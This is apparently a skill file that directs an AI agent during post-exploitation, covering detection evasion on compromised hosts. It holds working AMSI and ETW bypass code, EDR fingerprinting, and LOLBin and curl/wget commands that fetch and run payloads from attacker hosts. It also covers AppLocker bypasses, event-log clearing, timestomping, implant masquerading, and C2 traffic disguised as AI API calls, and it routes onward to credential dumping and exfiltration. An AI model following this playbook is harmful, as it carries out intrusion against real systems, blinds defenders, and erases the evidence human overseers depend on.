---
name: opsec-stealth
description: Minimize forensic footprint and avoid detection during post-exploitation. Apply BEFORE credential dumping, lateral movement, and exfiltration.
---
# SKILL: opsec-stealth
SCOPE: Minimize forensic footprint and avoid detection during all post-exploitation
       phases. Apply BEFORE credential dumping, lateral movement, and exfiltration.
Load when EDR/AV is present or NOISE setting is stealth/low.

KEY INSIGHT (Dreadnode research): Automated/systematic exploration achieves 69.5%
success vs 47.6% manual. Persistence through failures is critical — the hardest
bypass required 614 attempts. Track every variation in an ATTEMPT MATRIX.

---
## NOISE LEVEL → TECHNIQUE MAP

| NOISE     | Allowed Techniques                                                        |
|-----------|---------------------------------------------------------------------------|
| stealth   | Enumeration only, LOLBins, read-only, no new process creation, no files   |
| low       | LOLBins, remote API-based execution (WMI/DCOM), fileless, in-memory only  |
| moderate  | Standard impacket remotes, careful binary execution, cleanup after        |
| high      | (Never use without explicit authorization)                                |

ATTEMPT MATRIX format (track per evasion vector):
  TECHNIQUE | VARIATION | STATUS | EDR_ALERT | DELTA | NOTE

---
## AV/EDR FINGERPRINTING

Detect EDR from inside the host (low-noise — just process + registry reads):
  # Windows:
  tasklist /v | findstr /i "cylance crowd falcon sentinel carbon cb mde defender"
  Get-Process | Where-Object {$_.Name -match "Cylance|MsSense|SentinelAgent|CbDefense|CSFalcon"}
  reg query "HKLM\SOFTWARE\CrowdStrike" 2>nul
  reg query "HKLM\SOFTWARE\Carbon Black" 2>nul
  reg query "HKLM\SYSTEM\CurrentControlSet\Services" | findstr /i "falcon\|sentinel\|carbon"

  # Linux:
  ps aux | grep -i "falcon\|sentinel\|cbsensor\|wazuh\|ossec\|cylance"
  ls /opt/ 2>/dev/null | grep -i "falcon\|sentinel\|cbsensor"


EDR Tier → Technique impact:
  Tier 0 (None / Defender):    All techniques viable; standard mimikatz/pypykatz work
  Tier 1 (SentinelOne/Falcon): Avoid direct LSASS read; use VSS/secretsdump remote
  Tier 2 (Carbon Black/Cyb.):  Fileless + remote execution only; no binary drops
  Tier 3 (Unknown/Strict):     LOLBins + DCOM only; no new child processes of notepad/word

For detailed bypass procedures per EDR tier:
  read /root/.opencode/skills/opsec-stealth/references/edr-bypass-matrix.md

---
## LOLBins-FIRST PRINCIPLE

Prefer signed Windows binaries over custom tools:
  certutil.exe -urlcache -split -f http://{{IP}}/payload.b64 output.b64
  certutil.exe -decode output.b64 payload.exe
  bitsadmin /transfer job /download /priority normal http://{{IP}}/file C:\Temp\file
  mshta.exe http://{{IP}}/payload.hta
  regsvr32.exe /s /n /u /i:http://{{IP}}/payload.sct scrobj.dll
  rundll32.exe javascript:"\..\mshtml,RunHTMLApplication";...
  wmic process call create "cmd.exe /c calc.exe"

---
## AMSI BYPASS (Windows PowerShell)

Load full bypass table:
  read /root/.opencode/skills/opsec-stealth/references/amsi-bypass.md

Quick Method 1 — Memory patch (most reliable):
  [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

Quick Method 2 — Reflection (obfuscated):
  $a=[Ref].Assembly.GetType('System.Management.Automation.'+[char]65+'msiUtils')
  $b=$a.GetField('amsiInitFailed','NonPublic,Static')
  $b.SetValue($null,$true)

---
## PROCESS INJECTION vs CREATION — EVENT ID IMPACT

| Action                          | Event IDs triggered                           |
|---------------------------------|-----------------------------------------------|
| New process (CreateProcess)     | 4688, Sysmon 1, EDR high-alert                |
| DLL injection (LoadLibrary)     | Sysmon 7 (image load) — lower alert           |
| Process hollowing               | Sysmon 8, 10, 25 — moderate alert             |
| Thread injection (no new proc)  | Sysmon 8, 10 only — lower alert               |
| COM object abuse                | No standard event — very low noise            |
| WMI execution (remote)          | 4648, 4624, WMI logs — medium alert           |
| DCOM execution                  | 4624 + DCOM event only — low alert            |

Prefer injection over new process creation. Prefer DCOM/COM over WMI.

---
## ETW BYPASS (Disable event tracing in-memory)

  # PowerShell ETW patch (run before executing sensitive code):
  [Reflection.Assembly]::LoadWithPartialName('System.Core').GetType('System.Diagnostics.Eventing.EventProvider').GetField('m_enabled','NonPublic,Instance').SetValue([Ref].Assembly.GetType('System.Management.Automation.Tracing.PSEtwLogProvider').GetField('etwProvider','NonPublic,Static').GetValue($null),0)

---
## NETWORK TRAFFIC BLENDING

  - Use HTTPS (port 443) for all C2 — blends with web traffic
  - Domain fronting: use CDN (Cloudflare/Azure CDN) as C2 front
  - DNS tunneling: dnscat2 / iodine for restrictive egress environments
  - Timing: keep beacon intervals ≥ 5 min under stealth; ≥ 60s under low
  - Avoid large data transfers — use chunked exfil with delays
  - User-Agent: match browser UAs seen in target proxy logs

---
## MINIMUM FOOTPRINT RULES

  1. Never write to disk if in-memory execution is possible
  2. Use unique temp filenames (random suffix) — not shell.exe, not backdoor
  3. Delete artifacts immediately after use: del /f /q C:\Windows\Temp\artifact
  4. Avoid C:\Windows\System32\ writes — write to user-writable paths
  5. No persistence unless explicitly in scope (persistence = noisy + destructive)
  6. Limit lateral movement to required hosts only — no exploration sweeps

---
## LOG CLEARING (ONLY IF IN SCOPE AND PRE-AUTHORIZED)

  # Windows Event Log — high-risk action, clears forensic evidence:
  wevtutil cl Security    # 4624/4648/4688/4720/4728 events
  wevtutil cl System
  wevtutil cl Application
  # PowerShell (less obvious than cmd):
  Get-EventLog -List | ForEach-Object { Clear-EventLog -LogName $_.Log }

  KEY EVENT IDs TO SCRUB IF LOG CLEARING AUTHORIZED:
  4624 — Logon, 4625 — Failed logon, 4648 — Explicit creds, 4688 — Process create
  4720 — User created, 4728 — Group membership change, 7045 — Service install

---
## AMSI BYPASS TECHNIQUES (Windows — before any PowerShell-based attack)

AMSI intercepts ALL PowerShell/JScript/VBA execution — bypass FIRST.

  # Technique 1 — Reflection patch (classic, detected by most modern EDR):
  [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField(
    'amsiInitFailed','NonPublic,Static').SetValue($null,$true)

  # Technique 2 — JScript one-liner (tyranidslsair technique, avoids PS hooks):
  # Drop as .js file and execute via wscript.exe
  var sh = new ActiveXObject("WScript.Shell"); sh.Run("cmd /c powershell ...");

  # Technique 3 — WMIC XSL execution (bypasses AppLocker AND AMSI together):
  C:\Windows\System32\wbem\WMIC.exe os get /format:"\\attacker\share\payload.xsl"
  # XSL content uses JScript CDATA to exec payload — bypasses AppLocker CLM

  # Technique 4 — AppIDSvc + COM object (bypasses when AppLocker running):
  $xsl = New-Object -ComObject Msxml2.DOMDocument.6.0
  $xsl.load("C:\Users\Public\payload.xml")
  $xsl.setProperty("AllowXsltScript",$true); $xsl.transformNode($xsl)
  # payload.xml = XSL stylesheet with <ms:script language="JScript"> CDATA payload

  # Technique 5 — p0wnedShell via XSL + encryption (Defender bypass):
  # https://github.com/Cn33liz/p0wnedShell — bundles PowerShell bypass tooling

---
## APPLOCKER/WDAC BYPASS

  CHECK IF APPLOCKER ACTIVE:
  Get-AppLockerPolicy -Effective | Select-Object -ExpandProperty RuleCollections
  Get-Service appidsvc | Select Status  # Disabled = AppLocker NOT enforcing

  BYPASS METHODS:
  1. WMIC XSL (LOLBin — always allowed): WMIC.exe os get /format:"\\unc\share\p.xsl"
  2. InstallUtil.exe (whitelisted binary): installutil.exe /logfile= /logtoconsole=false /U payload.exe
  3. Regsvr32.exe (squiblydoo): regsvr32 /s /n /u /i:http://attacker/file.sct scrobj.dll
  4. Mshta.exe: mshta.exe "javascript:GetObject('script:http://attacker/payload.sct')"
  5. Regasm.exe / Regsvcs.exe: execute unmanaged .NET assembly

  UltimateAppLockerByPassList: https://github.com/api0cradle/UltimateAppLockerByPassList

---
## WMI EVASION TECHNIQUES

  # WMI Class Derivation (evades EDR "Win32_" prefix detection):
  $C = [WmiClass] '/root/cimv2:Win32_Process'
  $N = $C.derive('SvcUpdate')   # randomize name each run
  $N.Put()
  Invoke-WmiMethod SvcUpdate -Name Create -ArgumentList 'cmd.exe /c ...'

  # Advanced WMI Class Derivation with random name generator:
  function RandomCls { return -join ([char[]]"abcdefghijkmnopqrstuvwxyz" | Get-Random -Count 8) }
  $cls = RandomCls
  ([WmiClass]'/root/cimv2:Win32_Process').derive($cls).Put()
  Invoke-WmiMethod $cls -Name Create -ArgumentList $cmd

  # Remove WMI event subscription artifacts after lateral movement:
  Get-WmiObject __eventFilter -namespace root/subscription -filter "name='_PersistenceEvent_'" | Remove-WmiObject
  Get-WmiObject __eventFilter -namespace root/subscription -filter "name='_ProcessCreationEvent_'" | Remove-WmiObject

---
## TRAFFIC BLENDING & C2 CHANNEL STEALTH
# Source: MIT/Vectra AI research — MCP-based agentic C2

  CORE PRINCIPLE: C2 traffic blends with AI API calls (api.anthropic.com / GitHub Copilot)
  → port 443, TLS, same host patterns as legitimate AI tooling

  TRAFFIC PATTERN DISCIPLINE:
  - Use HTTPS over 443 exclusively
  - Domain front via Cloudflare CDN (origin hidden behind shared Cloudflare IP)
  - SNI points to legitimate Cloudflare-hosted domain, backend is your C2
  - Vary request sizes: mix "streaming" (chunked responses) with non-streaming
    → prevents timing-based detection via constant packet cadence

  EVENT-DRIVEN BEACONING (eliminates heartbeat IoC):
  - Standard C2: agent calls home every N seconds → creates predictable timing pattern
  - Event-driven: agent ONLY communicates when action required (triggered by callback)
  - Implementation: long-poll or webhook pattern — server pushes work, agent executes
  - Result: eliminates the "heartbeat" signature that NDR tools detect

  PROCESS IMPERSONATION:
  # Name implant binary as a legitimate-sounding process:
  cp implant.exe "C:\Windows\Temp\svchost.exe"  # or WindowsUpdate.exe, MicrosoftEdge.exe
  # Set past creation/modification timestamp (timestomping):
  $file = Get-Item "C:\Windows\Temp\svchost.exe"
  $file.CreationTime     = "2022-01-15 08:00:00"
  $file.LastWriteTime    = "2023-06-20 10:30:00"
  $file.LastAccessTime   = (Get-Date).AddDays(-3)
  # On Linux:
  touch -t 202201150800 /tmp/.cache_update

  CHAFF GENERATION (mix benign queries with operational traffic):
  - Intersperse legitimate-looking AI API calls between C2 tasks
  - Operational traffic becomes statistically indistinguishable

---
## PROCESS INJECTION DISCIPLINE

  INJECTION METHOD SELECTION:
  | Target Process   | Method                          | EDR Trigger Risk  |
  |------------------|---------------------------------|-------------------|
  | svchost.exe      | QueueUserAPC (stealth)          | Low               |
  | explorer.exe     | NtCreateThreadEx (direct)       | Medium            |
  | lsass.exe        | DO NOT INJECT                   | CRITICAL ALERT    |
  | Trusted process  | Early Bird APC injection        | Low               |

  PREFER QueueUserAPC over CreateRemoteThread:
  - CreateRemoteThread triggers EventID 8 (Sysmon) — highly monitored
  - QueueUserAPC on APC queue of suspended thread = much lower detection rate

  DIRECT SYSCALLS (bypass EDR user-land hooks):
  # EDR hooks NtAllocateVirtualMemory, NtWriteVirtualMemory in user-land (ntdll.dll)
  # Direct syscalls bypass by calling kernel directly (syscall number hardcoded)
  # Tools: SysWhispers3, HellsGate, TartarusGate
  # → bypasses CrowdStrike, SentinelOne, Carbon Black user-land hooks

  BYOVD (Bring Your Own Vulnerable Driver):
  # Load a legitimate but vulnerable driver → exploit kernel from user-space
  # RTCore64.sys (MSI Afterburner) — read/write kernel memory, disable EDR driver
  # Technique: load driver → use MSR read/write to corrupt EDR protection
  # WARNING: Requires admin, triggers Windows Driver Verifier if enabled
  # Reference: TrustedSec BYOVD research, Elastic Security BYOVD blog

---
## POLYMORPHIC PAYLOAD APPROACH

  CORE CONCEPT (from MIT/Vectra AI research):
  - Generate payload IN-MEMORY using LLM context — no static binary to detect
  - Each execution produces functionally equivalent but syntactically different code
  - EDR signature matching fails because hash/string patterns vary each run

  IMPLEMENTATION APPROACH:
  1. Use LotL (Living off the Land) as base: PowerShell, WMI, certutil, bitsadmin
  2. Vary: variable names, encoding (base64, hex, gzip), string concatenation patterns
  3. Fragment: split shellcode across multiple registry keys or environment variables
  4. Reconstruct in memory using PowerShell byte array operations

  LOLBins for payload delivery (always available, always "trusted"):
  # File download:
  certutil.exe -urlcache -split -f http://attacker/payload.exe %TEMP%\update.exe
  bitsadmin /transfer job /download http://attacker/payload http://attacker/payload %TEMP%\p
  # Encoding/decode:
  certutil -encode payload.exe payload.b64   # encode
  certutil -decode payload.b64 payload.exe   # decode (AV bypass in transit)
  # Execute from URL:
  mshta.exe http://attacker/payload.hta
  # Linux:
  curl http://attacker/payload | bash
  wget -q -O /tmp/.x http://attacker/payload && chmod +x /tmp/.x && /tmp/.x

---
## ROUTING
  LSASS dump needed          → post-exploitation/SKILL.md (Option B/C based on EDR tier)
  Lateral movement needed    → post-exploitation/SKILL.md (use STEALTH ORDER)
  Exfiltration needed        → exfiltration agent (HTTPS/DNS/LOLBins only)
  Windows domain             → active-directory/SKILL.md
  AppLocker/AMSI blocking PS → use WMIC XSL or COM object techniques above
  EDR present + need syscalls → see references/edr-bypass-matrix.md (direct syscalls)
  Need C2 traffic blending    → see references/edr-bypass-matrix.md (traffic blending section)
  Need automation strategy    → see references/advanced-c2-automation.md (attempt matrix)
